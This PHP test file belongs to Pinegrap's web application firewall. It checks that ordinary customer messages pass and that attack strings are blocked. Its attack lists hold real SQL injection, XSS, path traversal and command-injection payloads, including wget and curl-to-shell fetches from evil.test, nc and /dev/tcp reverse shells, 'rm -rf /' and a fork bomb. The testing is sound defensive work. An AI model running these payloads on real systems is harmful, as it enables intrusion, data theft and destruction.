<?php
/**
 * Pinegrap - Enterprise Website Platform
 *
 * The signature scan against a corpus: what honest visitors type (Turkish and
 * English prose, product names, addresses, searches) must score under the
 * Medium threshold, real attack payloads at or over it. Each value is scanned
 * as a form field (BODY) and as a query parameter (ARGS) by waf_scan_value(),
 * the per-value half of waf_scan_request().
 *
 * @author      Erdal Güral (Kodpen)
 * @link        https://kodpen.com
 * @copyright   2017–2026 Kodpen
 * @license     https://opensource.org/licenses/mit-license.html MIT License
 */

if (!defined('PG_TEST_RUNNER')) {
	exit;
}

require_once(PG_FUNCTIONS_DIR . '/waf.php');

// Medium, the default sensitivity (waf_threshold()).
function waf_rules_corpus_test_threshold()
{
	return 10;
}

function waf_rules_corpus_test_scan($target, $value)
{
	$result = array('score' => 0, 'hits' => array());
	waf_scan_value($target, $value, $result);

	$ids = array();

	foreach ($result['hits'] as $hit) {
		$ids[] = $hit['id'] . ' "' . $hit['matched'] . '"';
	}

	return array($result['score'], implode(', ', $ids));
}

function waf_rules_corpus_test_honest()
{
	return array(
		// The sentences found refused on a live site.
		'Home Theater System (5.1) black',
		'Our heating system (installed 2019) needs service.',
		'Siparis no 5512; ID 99812 teslim edilmedi.',
		'Is makinesi ariyorum; CAT 320 ekskavator var mi?',
		'Building B; Rm 204',
		'Calle Mayor 5; CP 28013',
		'Lutfen beni arayin; ping atarsaniz sevinirim',
		'Evcil hayvanim var | cat ve kopek',
		'He said "great" and I like it.',
		'Rock "n" and Roll = hayat',
		'I sleep (badly) since the surgery.',
		'The union will select a new board next week.',
		'Fiyat 100 TL and 2 = 2 adet',
		'Web sitenizdeki <form> calismiyor',
		'the price is < base rate',
		'Onload = sayfa acilinca calisan olay degil mi?',
		'cmd.exe acilmiyor',
		'edwin.iniesta@gmail.com',
		'file://sunucu/paylasim/rapor.docx',
		'https://example.com/a/../../b.jpg',

		// More of the same kind.
		'Sipariş numaram 10234; kargo hâlâ gelmedi, yardımcı olur musunuz?',
		'Ürün açıklamasında "su geçirmez" yazıyor ama yağmurda ıslandı.',
		'Merhaba, 3 adet ürün aldım ve 1 tanesi kırık geldi.',
		'Atatürk Mah. 1203. Sok. No: 5/3 Çankaya / Ankara',
		'Kat: 2; Daire: 7 (zil çalışmıyor, lütfen arayın)',
		'Fatura adresi | teslimat adresi aynı',
		'Beden: M / L arası; renk: lacivert',
		'Samsung Galaxy S24 Ultra (512 GB) - Titanium Black',
		'USB-C to HDMI adapter (4K@60Hz) & charger',
		'Bosch Serie 6 washing machine; WAU28PH0TR',
		'O\'Brien\'s Pub -- best fish & chips',
		'Children (ages 3-6) select their own books from the shelf.',
		'Please call me back; my number is 0532 111 22 33',
		'Can you ship to 221B Baker Street, London NW1 6XE?',
		'I want to cancel my order and get a refund = full price?',
		'The meeting is at 10:00 or 11:00 - whichever suits you.',
		'Our system (Windows 11) cannot open the invoice PDF.',
		'Kedi maması | köpek maması | kuş yemi',
		'Kampanya: 2 al 1 öde (sadece bugün)',
		'Union Jack t-shirt, select size below',
		'He wrote: "is it on sale" or "is it new"?',
		'Product sizes: S < M < L',
		'Tarifi: un, şeker ve süt = kek',
		'Her şey yolunda, sistem (yeni) güzel çalışıyor.',
		'smart TV system(s) on sale',
		'Mail me at ali.veli@example.com.tr; thanks!',
		'search: sleep mask',
		'iframe nedir',
		'Onerror ne demek?',

		// Words that begin with "on" beside a "<" or an equals sign.
		'Stokta <A12 onay = bekliyor, online = evet>',
		'a <b and only = c, once = d',
		'oninput = kullanici yazinca calisan olay mi?',
		'Onplay = video baslayinca mi calisir?',
		'Is my parcel ontrack = yes or no?',
	);
}

function waf_rules_corpus_test_attacks()
{
	return array(
		// SQL injection
		"' or '1'='1",
		"' OR 1=1--",
		'" or ""="',
		"admin' or 'x' like 'x",
		"' or x=x--",
		'1 or 1=1',
		"1' and 1=1#",
		'1 UNION SELECT username, password FROM user',
		"' UNION ALL SELECT NULL,NULL--",
		'1 union/**/select 1,2,3',
		"1'union(select 1)",
		'1 AND SLEEP(5)',
		"1' AND IF(1=1,SLEEP(5),0)--",
		'1; SELECT pg_sleep(5)',
		"1'; WAITFOR DELAY '0:0:5'--",
		'1 and benchmark(5000000,md5(1))',
		'1 and sleep((select 5))',
		"'; DROP TABLE user--",
		'1 and extractvalue(1,concat(0x7e,version()))',
		'select * from information_schema.tables',

		// Cross-site scripting
		'<script>alert(1)</script>',
		'<img src=x onerror=alert(1)>',
		'" onmouseover="alert(1)',
		'<svg onload=alert(1)>',
		'<svg/onload=alert`1`>',
		'<body onload="window.location=\'https://evil.test\'">',
		'<a onclick=top[\'al\'+\'ert\'](1)>x</a>',
		'<x onfocus=&#97;lert(1) autofocus>',
		'<iframe src="https://evil.test"></iframe>',
		'<form action="https://evil.test/collect"><input name=p></form>',
		'<meta http-equiv="refresh" content="0;url=https://evil.test">',
		'<base href="https://evil.test/">',
		'<object data="https://evil.test/x.swf"></object>',
		'<embed src=https://evil.test/x.swf>',

		// Path traversal and file inclusion
		'../../etc/passwd',
		'../../../../config.php',
		'..\\..\\windows\\win.ini',
		'%2e%2e%2f%2e%2e%2fetc%2fpasswd',
		'c:\\windows\\system32\\cmd.exe',
		'C:/boot.ini',
		'cmd.exe /c dir',
		'php://filter/convert.base64-encode/resource=index.php',
		'php://input',
		'phar://uploads/x.jpg/shell',
		'data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8+',
		'file:///etc/passwd',
		'file://localhost/etc/passwd',
		'expect://id',
		'/proc/self/environ',

		// Command execution
		'; cat /etc/passwd',
		'| ls -la',
		'; wget http://evil.test/x.sh',
		'&& curl https://evil.test/x.sh | sh',
		'| nc 203.0.113.9 4444 -e /bin/sh',
		'; bash -i >& /dev/tcp/203.0.113.9/4444 0>&1',
		'; rm -rf /',
		'; ping -c 3 127.0.0.1',
		'; uname -a',
		"%0acat /etc/passwd",
		"system('id');",
		'system("ls -la");',
		pg_test_join('system', '($_', 'GET[c]);'),
		'shell_exec(\'whoami\')',
		'passthru(base64_decode($_POST[x]));',
		'system (\'id\')',
		'proc_open($cmd, $spec, $pipes)',
		"preg_replace('/.*/e', 'system(\"id\")', '')",
		'${jndi:ldap://evil.test/a}',
		'() { :; }; /bin/bash -c id',

		// Forms the rule set caught before it was narrowed, which it must
		// still catch: comments and the other spacing MySQL skips between
		// UNION and SELECT, a command that needs no argument, a handler
		// inside a tag whatever its value, a bare tag that acts alone.
		"1 UNION#x\nSELECT 1",
		"1 UNION-- x\nSELECT 1",
		"1 union\xA0select 1",
		"1 union\xC2\xA0select 1",
		'1 UNION/*!50000SELECT*/ 1',
		'&& whoami ',
		'; id',
		';id;',
		'$(whoami)',
		'`id`',
		'; ls foo',
		'; rm x',
		'; cp a b',
		'; cat passwd',
		'; cat config.php',
		'| nc evil.test 4444',
		'; chmod 777 x',
		'system(id)',
		'system(@$_GET[x])',
		"1 and sleep('5')",
		'1 and sleep(rand())',
		"' or name like '%",
		"' or x=y--",
		'1) or 1=1 (',
		'1 or 1=1 group by 1',
		'<svg><animate onbegin=alert(1)>',
		'<iframe>',
		'<form><button formaction=javascript:alert(1)>X',
		'<img src=x onerror=alert>',
		'<img src=x onerror=1&&alert(1)>',
		'<img src=x onerror=(alert)(1)>',
		"<img src=x onerror=new Function('alert(1)')()>",
		'cmd.exe',
		'"cmd.exe"',
		'xcmd.exe /c dir',
		'xwin.ini',
		'file://C:/windows/win.ini',
		'file://./etc/passwd',
	);
}

// Messages about code, a path, a map or a mail, typed into a form's text box.
// They pass there alone: in a query parameter the same text is still refused.
function waf_rules_corpus_test_honest_messages()
{
	return array(
		"From: a@example.com\r\nTo: b@example.com\r\nSubject: Order\r\nDate: Mon, 5 Oct 2026 10:00:00 +0200\r\nContent-Type: text/plain; charset=utf-8\r\n\r\nHello",
		'Should I use `id` or `python` here?',
		'Is 2 and 2 = 4',
		'Do you have it in "Red" or "red" = "dark red"?',
		'My baby can sleep(8) hours',
		'Here is the map: <iframe src="https://www.google.com/maps/embed?pb=1"></iframe>',
		'My <svg> file does not upload',
		'function () { a(); };',
		'The log is in /var/log/apache2/error.log',
		'I edited /etc/hosts on my computer',
		'The folder C:\\Windows\\System32 is full',
		'../../images/a.png is not shown',
		"I got this mail, is it yours?\r\n\r\nFrom: a@example.com\r\nTo: b@example.com\r\nSubject: Order\r\nDate: Mon, 5 Oct 2026 10:00:00 +0200\r\nContent-Type: text/plain; charset=utf-8\r\n\r\nHello",
		'Is 3 and 4 = 7 or did I count wrong?',
		'Our baby can sleep (8) hours now',
		'Bebeğim gece sleep(8) saat uyuyor',
		'Here is our salon: <iframe src="https://www.google.com/maps/embed?pb=!1m18!1m12!1m3!1d3010.2!2d28.97!3d41.01!2m3!1f0!2f0!3f0!3m2!1i1024!2i768!4f13.1!3m3!1m2!1s0x14cab9be92011c27%3A0x236e6f6f37444fae!2sTaksim%20Meydan%C4%B1!5e0!3m2!1str!2str!4v1600000000000" width="600" height="450" style="border:0;" allowfullscreen="" loading="lazy" referrerpolicy="no-referrer-when-downgrade"></iframe>',
		'<iframe width="560" height="315" src="https://www.youtube.com/embed/dQw4w9WgXcQ?si=abcDEF123" title="YouTube video player" frameborder="0" allow="accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; web-share" referrerpolicy="strict-origin-when-cross-origin" allowfullscreen></iframe>',
		'The <iframe> of the map is empty on my phone',
		'Sayfadaki <iframe> görünmüyor, yardım eder misiniz?',
		'Mein <svg> Logo wird nicht angezeigt',
		'Le fichier <svg> ne s\'affiche pas',
		'El archivo <svg> no se sube',
		'Which is better, <object> or <embed> for a PDF?',
		'Is the <marquee> tag still allowed?',
		'Wie schreibe ich eine Formel mit <math> auf der Seite?',
		'The access log is at /var/log/nginx/access.log, can you look?',
		'Günlük dosyası /var/log/apache2/error.log içinde duruyor',
		'Die Datei /var/log/syslog ist sehr gross',
		'Le journal est dans /var/log/mysql/error.log depuis hier',
		'El registro /var/log/messages no se abre',
		'Do I need to change /etc/hosts for this?',
		'Bilgisayarımda /etc/hosts dosyasını değiştirdim',
		'My /etc/my.cnf has the wrong port, which one do you use?',
		'/var/log/syslog is 20 GB, is that normal?',
		'Look in `/var/log/apache2/error.log` for the message',
		'C:\\Windows\\System32 klasörü dolu, ne yapmalıyım?',
		'Missing file C:\\Windows\\System32\\msvcp140.dll when I start the program',
		'The file C:\\Windows\\System32\\kernel32.dll is damaged',
		'Can I delete C:\\WINDOWS\\system32\\spool\\PRINTERS safely?',
		'How do I open cmd.exe?',
		'../../images/logo.svg is broken on the contact page',
		'The picture ../../img/team/photo.jpg does not load',
		'Das Bild ../../bilder/logo.png fehlt auf der Seite',
		'My stylesheet ../../css/style.min.css gives a 404',
		'What is the difference between `python` and `ruby`?',
		'The command `curl` is not found on my server',
		'Kann ich `bash` oder `sh` benutzen?',
		'`python` komutu çalışmıyor, ne yapmalıyım?',
		'Is `rm` safe to use here?',
		'Which `id` should I put into the form?',
		'Is `python3` the right name on my server?',
		'Why does function () { init(); }; not run?',
		'var a = function () { return total(); }; is my code',
		'الملف /etc/hosts على جهازي لا يعمل',
	);
}

// The attacks those messages resemble, and the messages the text itself
// cannot tell from one.
function waf_rules_corpus_test_near_attacks()
{
	return array(
		'1 and 1=2',
		'5 and 2 = 4',
		'Room 1 and 1=2',
		'Test 1 or 1=1',
		'\' or 1 = 1',
		'x\' or 2 and 2 = 4',
		'x\' or not 2 and 2 = 4',
		'1 or 2 and 2 = 4',
		'0 or binary 2 and 2 = 4',
		'" or "a"="a',
		'x" or "a"="a"',
		'a b c "x" or "x"="x"',
		'a b c "or" or "a"="b"',
		'1 or sleep(5)',
		'x\' or sleep(5) and \'1',
		'test and sleep(5) and test',
		'can sleep(8) hours or sleep(5)',
		'select sleep(5) from dual',
		'name rlike sleep(5) xyz',
		'if(1,sleep(5),0)',
		'SELECT name FROM users UNION SELECT name FROM old_users',
		'<iframe src="https://www.google.com/maps/embed?pb=1" onload="alert(1)"></iframe>',
		'<iframe src="https://www.google.com.evil.test/maps/embed?pb=1"></iframe>',
		'<iframe src="https://www.google.com@evil.test/maps/embed?pb=1"></iframe>',
		'<iframe src="https://www.google.com/url?q=https://evil.test"></iframe>',
		'<iframe src="https://evil.test" src="https://www.google.com/maps/embed?pb=1"></iframe>',
		'<iframe srcdoc="x" src="https://www.google.com/maps/embed?pb=1"></iframe>',
		'<iframe src="https://www.google.com/maps/embed?pb=1" style="position:fixed;top:0"></iframe>',
		'<iframe src="https://www.google.com/maps/embed?pb=1"></iframe><a href="javascript:alert(1)">x</a>',
		'<svg>',
		'<svg><a xlink:href="javascript:alert(1)">',
		'my nice <svg> file <a href=x>',
		'my nice <svg/onload=x> file is here',
		'My <svg onload=alert(1)> file does not upload',
		'my nice <iframe src=x> does not load',
		'<link rel="stylesheet" href="https://example.com/a.css"> does not load',
		'Why does <script src="app.js"></script> not run on my page?',
		'onclick="openMenu()" does nothing',
		'/etc/hosts',
		'/var/log/apache2/access.log',
		'cat /etc/hosts',
		'; tail /var/log/syslog',
		'| more /etc/hosts',
		"127.0.0.1\ntail /var/log/syslog",
		"127.0.0.1\nhead foo bar baz /etc/hosts",
		"127.0.0.1\nsudo cat x y z /etc/hosts",
		'The log is in /etc/passwd',
		'I edited /etc/shadow on my computer',
		'I read /var/log/../../etc/hosts on my pc',
		'a b c `tail /etc/hosts`',
		'the log is /var/log/x | sh',
		'/etc/hosts%00.png',
		'C:\\Windows\\System32',
		'the file C:\\Windows\\System32\\cmd.exe is here',
		'the file C:\\Windows\\System32\\config\\SAM is here',
		'type C:\\Windows\\System32\\drivers\\etc\\hosts',
		'win.ini',
		'a b c | cmd.exe',
		'x & cmd.exe',
		'../../images/a.png',
		'My dear old friend cat /etc/hosts and thank you very much',
		'My dear old friend CaT /etc/hosts and thank you very much',
		'Please tail (/var/log/syslog) and send it to me',
		'My dear old friend type C:\\Windows\\System32\\drivers\\etc\\hosts',
		'My dear old friend cat ../../images/a.png now or later',
		'Please curl ../../images/a.png for me today',
		'../../config.php is not shown',
		'../../../../etc/passwd is not shown',
		'../../images/a.png%00 is not shown here',
		'%2e%2e%2fimages/a.png is not shown',
		'`whoami`',
		'test `id`',
		'x`id`',
		'a b c`id`',
		'a b c `id`; ls',
		'please echo a b c `id` d',
		'Should I use `id.` or something else here',
		'Should I use `python3.11` or something else here',
		'Should I use `id x` or something else here',
		'Should I use `whoami` or something else here',
		'My dear old friend 127.0.0.1 `id`',
		'The old win.ini file is still there',
		'a b c `id -u` d',
		'a b c `rm -rf /` d',
		'x=`id`',
		'a b c $(id) d',
		"a b c\n`id`",
		'() { :; }; echo x',
		'function f() { id; }; f',
		'function f() { $(id); }; x',
		'function f() { a() { id; }; }; f',
		':(){ :|:& };:',
		"x\r\nContent-Type: text/html\r\n\r\n<html>",
		"a@example.com\r\nContent-Type: text/html",
		"a@example.com\r\nBcc: b@example.com\r\nContent-Type: text/html",
		"a@example.com\r\nFrom: b@example.com\r\nSubject: x\r\nDate: now\r\nContent-Type: text/html",
		"My nice subject\r\nContent-Type: text/html",
		"From: a\r\nSubject: b\r\nDate: c\r\nContent-Type: text/plain\r\nSet-Cookie: a=b",
		'I edited /etc/hosts on my computer <script>',
		'The log is in /var/log/syslog and 1 or 1=1',
	);
}

// What an honest visitor types stays under the threshold, as a form field
// and as a search parameter.
function test_waf_rules_corpus_honest_values_pass()
{
	foreach (waf_rules_corpus_test_honest() as $value) {
		foreach (array('BODY:message', 'ARGS:q') as $target) {
			list($score, $hits) = waf_rules_corpus_test_scan($target, $value);
			pg_assert_true($score < waf_rules_corpus_test_threshold(), $target . ' ' . $value . ' scored ' . $score . ': ' . $hits);
		}
	}
}

// A real attack payload still reaches the threshold in a query parameter,
// where every rule applies.
function test_waf_rules_corpus_attacks_are_refused()
{
	foreach (waf_rules_corpus_test_attacks() as $value) {
		list($score, $hits) = waf_rules_corpus_test_scan('ARGS:q', $value);
		pg_assert_true($score >= waf_rules_corpus_test_threshold(), 'ARGS:q ' . $value . ' scored ' . $score);
	}
}

function test_waf_rules_corpus_honest_messages_pass_in_a_form()
{
	foreach (waf_rules_corpus_test_honest_messages() as $value) {
		list($score, $hits) = waf_rules_corpus_test_scan('BODY:message', $value);
		pg_assert_same(0, $score, $value . ': ' . $hits);

		list($score) = waf_rules_corpus_test_scan('ARGS:q', $value);
		pg_assert_true($score >= waf_rules_corpus_test_threshold(), 'ARGS:q ' . $value . ' scored ' . $score);

		list($score) = waf_rules_corpus_test_scan('BODY:' . $value . ' (key)', $value);
		pg_assert_true($score >= waf_rules_corpus_test_threshold(), 'a field name ' . $value . ' scored ' . $score);
	}
}

// Plain, encoded and in mixed case, in a form field and in the address.
function test_waf_rules_corpus_near_attacks_are_refused()
{
	foreach (waf_rules_corpus_test_near_attacks() as $value) {
		foreach (array($value, rawurlencode($value)) as $written) {
			foreach (array('BODY:message', 'ARGS:q') as $target) {
				list($score) = waf_rules_corpus_test_scan($target, $written);
				pg_assert_true($score >= waf_rules_corpus_test_threshold(), $target . ' ' . $written . ' scored ' . $score);
			}
		}
	}

	foreach (array('X\' oR 1 = 1', 'A B C "X" oR "x"="X"', '1 Or SlEeP(5)', '<SvG>', '<IfRaMe SrC="https://evil.test"></iFrAmE>', '/Etc/Hosts', 'C:\\WINDOWS\\system32', 'tYpE C:\\WINDOWS\\system32\\drivers\\etc\\hosts and more words', 'WIN.INI', '%2E%2e%2Fimages/a.png') as $value) {
		list($score) = waf_rules_corpus_test_scan('BODY:message', $value);
		pg_assert_true($score >= waf_rules_corpus_test_threshold(), $value . ' scored ' . $score);
	}
}

// The attacks of the corpus are refused in a form field as well; the
// javascript: rule leaves form fields out.
function test_waf_rules_corpus_attacks_are_refused_in_a_form()
{
	foreach (waf_rules_corpus_test_attacks() as $value) {
		list($score) = waf_rules_corpus_test_scan('BODY:message', $value);
		pg_assert_true($score >= waf_rules_corpus_test_threshold(), 'BODY:message ' . $value . ' scored ' . $score);
	}
}

// An honest mention beside another sign counts in full, so Low sensitivity
// refuses the pair as before.
function test_waf_rules_corpus_a_mention_beside_another_sign_counts()
{
	list($score) = waf_rules_corpus_test_scan('BODY:message', 'I edited /etc/hosts on my computer <script>');
	pg_assert_same(20, $score);
}

// A path straight after a command's name is its argument; after a word of a
// sentence that is a command elsewhere too, it is a path.
function test_waf_rules_corpus_words_before_a_path()
{
	foreach (array('I cannot open /etc/hosts on my computer', 'The file /etc/hosts is empty here', 'I do not find /var/log/syslog on it', 'No more space, /var/log/syslog is full') as $value) {
		list($score, $hits) = waf_rules_corpus_test_scan('BODY:message', $value);
		pg_assert_same(0, $score, $value . ': ' . $hits);
	}
}

// A mention stands free. With a quote, a comment mark, a semicolon or an
// operator touching it on either side, the rule reads it as it is.
function test_waf_rules_corpus_a_mention_stands_free()
{
	$mentions = array(
		array('rce-shell', 'Should I use ', '`id`', ' or something else here'),
		array('sqli-numeq', 'Is ', '2 and 2 = 4', ''),
		array('sqli-tauto', 'Do you have it in ', '"Red" or "red" = "dark red"', ' for me'),
		array('sqli-timing', 'My little baby can ', 'sleep(8)', ' hours'),
		array('xss-tag', 'Here is the map: ', '<iframe src="https://www.google.com/maps/embed?pb=1"></iframe>', ''),
		array('xss-tag', 'My ', '<svg>', ' file does not upload'),
		array('rce-shellshock', 'Here is ', 'function () { a(); };', ''),
		array('lfi-unix', 'The log is in ', '/var/log/apache2/error.log', ''),
		array('lfi-unix', 'I edited ', '/etc/hosts', ' on my computer'),
		array('lfi-windows', 'The folder ', 'C:\\Windows\\System32', ' is full'),
		array('lfi-traverse', 'The picture ', '../../images/a.png', ' is not shown'),
		array('proto-crlf', "From: a@example.com\r\nSubject: b\r\nDate: c\r\n", 'Content-Type: text/plain', "\r\n\r\nHello"),
	);
	$patterns = array_column(waf_rules(), 're', 'id');

	foreach ($mentions as $mention) {
		list($rule, $before, $text, $after) = $mention;
		list($score, $hits) = waf_rules_corpus_test_scan('BODY:message', $before . $text . $after);
		pg_assert_same(0, $score, $before . $text . $after . ': ' . $hits);
		$read = 0;

		foreach (array("'", '"', ';', '--', '/*', '*/', '#', '||', '&&', '=', '|', '<', '`') as $sign) {
			foreach (array($before . $sign . $text . $after, $before . $text . $sign . $after) as $value) {
				if (preg_match($patterns[$rule], $value) !== 1) {
					continue;
				}

				$read++;
				list($score) = waf_rules_corpus_test_scan('BODY:message', $value);
				pg_assert_true($score >= waf_rules_corpus_test_threshold(), $value . ' scored ' . $score);
			}
		}

		pg_assert_true($read >= 13, $rule . ' was tried with ' . $read);
	}

	foreach (array('My little baby\' and sleep(8) hours', 'My little baby" and sleep(8) hours', 'My little baby can and sleep(8) hours') as $value) {
		list($score) = waf_rules_corpus_test_scan('BODY:message', $value);
		pg_assert_true($score >= waf_rules_corpus_test_threshold(), $value . ' scored ' . $score);
	}
}

// The attack samples that pass inside a sentence and would be refused without
// waf_honest_mentions(): array(rule => array(sample => a sentence that passes)).
// A field's name is scored without the mentions, so it gives the other figure.
function waf_rules_corpus_test_passing_in_a_sentence()
{
	$samples = array_merge(waf_rules_corpus_test_attacks(), waf_rules_corpus_test_near_attacks(), array(
		'/var/log/apache2/error.log',
		'C:\\Windows\\System32\\drivers\\etc\\hosts',
		'John Smith `id`',
	));
	$frames = array(
		array('Hello there my good friend ', ''),
		array('', ' is what I wrote to you'),
		array('Please look at this one: ', ' and thank you very much'),
	);
	$passing = array();

	foreach (array_unique($samples) as $sample) {
		$alone = array('score' => 0, 'hits' => array());
		waf_scan_value('BODY:message (key)', $sample, $alone);

		foreach ($frames as $frame) {
			foreach (array(1, 3) as $times) {
				$value = $frame[0] . implode(' ', array_fill(0, $times, $sample)) . $frame[1];
				list($without) = waf_rules_corpus_test_scan('BODY:message (key)', $value);
				list($with) = waf_rules_corpus_test_scan('BODY:message', $value);

				foreach (array(WAF_THRESHOLD_HIGH, WAF_THRESHOLD_MEDIUM, WAF_THRESHOLD_LOW) as $threshold) {
					if (($without >= $threshold) && ($with < $threshold) && !isset($passing[$alone['hits'][0]['id']][$sample])) {
						$passing[$alone['hits'][0]['id']][$sample] = $value;
					}
				}
			}
		}
	}

	return $passing;
}

// The figure by rule. A wider list of mentions that lets another sample
// through turns this red; every other rule lets none through.
function test_waf_rules_corpus_attacks_inside_a_sentence_are_counted()
{
	$figure = array_map('count', waf_rules_corpus_test_passing_in_a_sentence());
	ksort($figure);

	pg_assert_same(array('lfi-traverse' => 1, 'lfi-unix' => 3, 'lfi-windows' => 3, 'rce-shell' => 4, 'xss-tag' => 2), $figure);
}

// One request has a bounded number of mentions, over all its fields; past it
// the rules read the text as it stands.
function test_waf_rules_corpus_mentions_are_bounded()
{
	$line = "The log is in /var/log/syslog today\r\n";

	list($score) = waf_rules_corpus_test_scan('BODY:message', str_repeat($line, 10));
	pg_assert_same(0, $score, 'ten in a message');

	list($score) = waf_rules_corpus_test_scan('BODY:message', str_repeat($line, 100));
	pg_assert_same(10, $score, 'a hundred in a message');

	$result = array('score' => 0, 'hits' => array());

	for ($field = 0; $field < 60; $field++) {
		waf_scan_value('BODY:' . $field, $line, $result);
	}

	pg_assert_true($result['score'] >= 10, 'spread over many fields');
}

// Long runs of the signs the patterns look for end without a PCRE failure,
// which would leave the attack at their end unread.
function test_waf_rules_corpus_long_runs_are_read_to_the_end()
{
	foreach (array("'", '"', ' ', '/', '../', 'a ', '\\', '`', "\n", '../../a.png ', '/var/log/a ', '<svg> ', 'function () { a(', '<iframe width="1" ') as $run) {
		$value = substr(str_repeat($run, 8000), 0, 8000) . ' <script>';
		list($score, $hits) = waf_rules_corpus_test_scan('BODY:message', $value);
		pg_assert_contains('xss-script', $hits, json_encode($run));
		waf_read_past('lfi-traverse', $value, false);
		pg_assert_same(PREG_NO_ERROR, preg_last_error(), json_encode($run));
	}
}

// Every event attribute a browser knows, in a tag whatever its value and
// broken out of an attribute with code: what Chromium's elements, document
// and window list, then those of Firefox, Safari and older browsers.
function test_waf_rules_corpus_every_browser_event()
{
	$events = 'onabort onafterprint onanimationcancel onanimationend onanimationiteration onanimationstart '
		. 'onappinstalled onautofill onauxclick onbeforecopy onbeforecut onbeforefilter onbeforeinput '
		. 'onbeforeinstallprompt onbeforematch onbeforepaste onbeforeprint onbeforetoggle onbeforeunload '
		. 'onbeforexrselect onbegin onblur oncancel oncanplay oncanplaythrough onchange onclick onclose '
		. 'oncommand oncomplete oncontentvisibilityautostatechange oncontextlost oncontextmenu '
		. 'oncontextrestored oncopy oncuechange oncut ondblclick ondrag ondragend ondragenter ondragleave '
		. 'ondragover ondragstart ondrop ondurationchange onelementgeometryupdate onemptied onencrypted '
		. 'onend onended onenterpictureinpicture onerror onfocus onfocusreset onformdata onfreeze '
		. 'onfullscreenchange onfullscreenerror ongamepadconnected ongamepaddisconnected '
		. 'ongamepadrawinputchanged ongotpointercapture onhashchange oninput oninstallresult oninvalid '
		. 'onkeydown onkeypress onkeyup onlanguagechange onleavepictureinpicture onload onloadeddata '
		. 'onloadedmetadata onloadstart onlocation onlostpointercapture onmessage onmessageerror '
		. 'onmousedown onmouseenter onmouseleave onmousemove onmouseout onmouseover onmouseup onmousewheel '
		. 'onmove onoffline ononline onoverscrollcancel onoverscrollchanging onoverscrollend '
		. 'onoverscrollstart onpagehide onpagereveal onpageshow onpageswap onpaint onpaste onpause onplay '
		. 'onplaying onpointercancel onpointerdown onpointerenter onpointerleave onpointerlockchange '
		. 'onpointerlockerror onpointermove onpointerout onpointerover onpointerup onpopstate '
		. 'onprerenderingchange onprogress onpromptaction onpromptdismiss onratechange onreadystatechange '
		. 'onrejectionhandled onrepeat onreset onresize onresume onscroll onscrollend onscrollsnapchange '
		. 'onscrollsnapchanging onsearch onsecuritypolicyviolation onseeked onseeking onselect '
		. 'onselectionchange onselectstart onslotchange onstalled onstorage onstream onsubmit onsuspend '
		. 'ontimeupdate ontimezonechange ontoggle ontrack ontransitioncancel ontransitionend '
		. 'ontransitionrun ontransitionstart onunhandledrejection onunload onvalidationstatuschange '
		. 'onvisibilitychange onvolumechange onwaiting onwaitingforkey onwebkitanimationend '
		. 'onwebkitanimationiteration onwebkitanimationstart onwebkitfullscreenchange '
		. 'onwebkitfullscreenerror onwebkittransitionend onwheel '
		. 'onpointerrawupdate ontouchstart ontouchmove ontouchend ontouchcancel onfocusin onfocusout '
		. 'onorientationchange ondevicemotion ondeviceorientation ondeviceorientationabsolute '
		. 'ondevicelight ondragexit onbeforescriptexecute onafterscriptexecute onmozfullscreenchange '
		. 'onmozfullscreenerror ongesturestart ongesturechange ongestureend onwebkitmouseforcewillbegin '
		. 'onwebkitmouseforcechanged onwebkitplaybacktargetavailabilitychanged '
		. 'onwebkitpresentationmodechanged onwebkitneedkey onbeforeload onshow onstart onfinish onbounce '
		. 'onzoom onactivate ondeactivate onbeforeactivate onpropertychange onlosecapture onmovestart '
		. 'onmoveend onresizestart onresizeend onhelp onstop onfilterchange onlayoutcomplete '
		. 'ondataavailable onmsgesturetap';

	foreach (explode(' ', $events) as $event) {
		foreach (array('<x ' . $event . '=y>', '<img src=x/' . strtoupper($event) . " =\ny>", '" ' . $event . '="alert(1)') as $value) {
			foreach (array('BODY:message', 'ARGS:q') as $target) {
				$result = array('score' => 0, 'hits' => array());
				waf_scan_value($target, $value, $result);
				pg_assert_true(in_array('xss-handler', array_column($result['hits'], 'id'), true), $target . ' ' . $value);
			}
		}
	}
}

// Thresholds and the scores of the rules stay as they were.
function test_waf_rules_corpus_scores_unchanged()
{
	$scores = array();

	foreach (waf_rules() as $rule) {
		$scores[$rule['id']] = $rule['score'];
	}

	foreach (array('sqli-union', 'sqli-tauto', 'sqli-numeq', 'sqli-timing', 'xss-handler', 'xss-tag', 'lfi-traverse', 'lfi-windows', 'lfi-wrapper', 'rce-shell', 'rce-php') as $id) {
		pg_assert_same(10, isset($scores[$id]) ? $scores[$id] : null, $id);
	}

	pg_assert_same(32, count($scores), 'no rule removed');
}

// The editor writes a letter or an ampersand as an entity: the semicolon that
// ends it is no command separator (#22633).
function test_waf_rules_corpus_an_entity_in_rich_text()
{
	$honest = array(
		'<p>Write your name &amp; id</p>',
		'<p>Please bring your passport &amp; id</p><p>Thank you</p>',
		'<p>K&oslash;ls ring, s&oslash;ls</p>',
		'<p>Name&nbsp;&amp;&nbsp;id</p>',
		'<p>cp&eacute;rm &#38; id &#x26; id</p>',
		'Tom &amp; id',
	);

	foreach ($honest as $value) {
		foreach (array('BODY:message', 'ARGS:q') as $target) {
			list($score, $rules) = waf_rules_corpus_test_scan($target, $value);
			pg_assert_same(0, $score, $target . ' ' . $value . ' ' . $rules);
		}
	}

	$attacks = array(
		'x &amp;&amp; id', 'x &#38;&#x26; id', 'x &amp;& id', 'x &&amp; id',
		'x&#59; id', 'x&semi;id', 'x&#x3b;&#32;id', 'x&#124;id', 'x&vert;ls', 'x&#96;id&#96;', 'x&#36;(id)', 'x&dollar;(id)',
		'x&#10;id', 'x&#x0a;id', 'x&NewLine;id', 'x&#13;id',
		'x; id', 'x&amp;; id', 'x;id&nbsp;', 'x;ls&eacute;', 'x&#59;ls&nbsp;', 'x; cat &#47;etc/hosts',
		'x&unknown;id', 'x&;id', 'x& amp;id', 'x&#;id', 'x&#x;id', 'x&#9999999;id', 'x&#0;id', 'x&amp;semi;id',
	);

	foreach ($attacks as $value) {
		foreach (array('BODY:message', 'ARGS:q') as $target) {
			list($score, $rules) = waf_rules_corpus_test_scan($target, $value);
			pg_assert_true($score >= waf_rules_corpus_test_threshold(), $target . ' ' . $value . ' ' . $score . ' ' . $rules);
			list($score) = waf_rules_corpus_test_scan($target, rawurlencode($value));
			pg_assert_true($score >= waf_rules_corpus_test_threshold(), $target . ' encoded ' . $value);
		}
	}
}
